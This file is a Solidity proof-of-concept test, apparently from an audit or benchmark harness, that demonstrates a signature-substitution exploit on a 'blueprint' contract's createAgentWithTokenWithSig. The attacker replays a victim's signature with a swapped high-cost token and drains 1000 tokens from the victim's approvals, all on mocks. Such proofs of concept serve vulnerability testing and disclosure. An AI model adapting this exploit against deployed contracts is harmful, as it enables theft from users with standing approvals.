// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        MockERC20 highCostToken = new MockERC20();
        (bytes memory sig, address victim) = generateSignature(
            keccak256("substitution-project"), "base64Proposal", "app.crestal.network"
        );
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(highCostToken));

        _setupPayments(address(highCostToken));
        _fundAndApprove(victim, address(highCostToken));

        uint256 beforeBal = highCostToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            keccak256("substitution-project"),
            "base64Proposal",
            address(0),
            "app.crestal.network",
            address(highCostToken),
            sig
        );

        uint256 afterBal = highCostToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 1000e18, "victim did not pay substituted high fee");
    }

    function _setupPayments(address highCostToken) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(highCostToken);
        blueprint.setCreateAgentTokenCost(address(mockToken), 1e18);
        blueprint.setCreateAgentTokenCost(highCostToken, 1000e18);
    }

    function _fundAndApprove(address victim, address highCostToken) private {
        mockToken.mint(victim, 10_000e18);
        MockERC20(highCostToken).mint(victim, 10_000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        MockERC20(highCostToken).approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }
}
